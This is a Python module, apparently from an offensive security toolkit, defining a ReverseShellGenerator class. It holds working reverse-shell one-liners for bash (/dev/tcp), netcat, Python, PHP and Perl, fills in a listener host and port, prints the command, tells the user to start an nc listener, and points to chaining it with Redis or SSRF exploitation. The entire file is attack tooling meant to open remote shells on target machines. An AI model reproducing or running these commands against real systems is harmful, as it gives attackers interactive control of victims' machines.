"""
Reverse Shell Generator
Generate various types of reverse shells for exploitation
"""

from utils.logger import Logger

class ReverseShellGenerator:
    def __init__(self, verbose=False):
        self.logger = Logger(verbose)
        self.shells = {
            "bash": "bash -i >& /dev/tcp/{lhost}/{lport} 0>&1",
            "nc": "nc -e /bin/bash {lhost} {lport}",
            "python": "python -c ''import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/bash\",\"-i\"])''",
            "php": "php -r ''$sock=fsockopen(\"{lhost}\",{lport});exec(\"/bin/bash -i <&3 >&3 2>&3\");''",
            "perl": "perl -e ''use Socket;$i=\"{lhost}\";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/bash -i\");}};''"
        }
    
    def generate(self, lhost, lport, shell_type="bash"):
        if shell_type not in self.shells:
            self.logger.error(f"Unknown shell type: {shell_type}")
            self.logger.info(f"Available types: {', '.join(self.shells.keys())}")
            return None
        
        cmd = self.shells[shell_type].format(lhost=lhost, lport=lport)
        return cmd
    
    def run(self, args):
        self.logger.banner("\n  REVERSE SHELL GENERATOR             \n")
        
        if not args.lhost or not args.lport:
            self.logger.error("Listener host and port required (--lhost, --lport)")
            return
        
        shell_cmd = self.generate(args.lhost, args.lport, args.shell_type)
        if shell_cmd:
            self.logger.success(f"Reverse shell command ({args.shell_type}):")
            print(f"\n{shell_cmd}\n")
            self.logger.warning(f"Start listener: nc -lvnp {args.lport}")
            self.logger.info("Integrate this with --redis-host or --ssrf-url for exploitation")
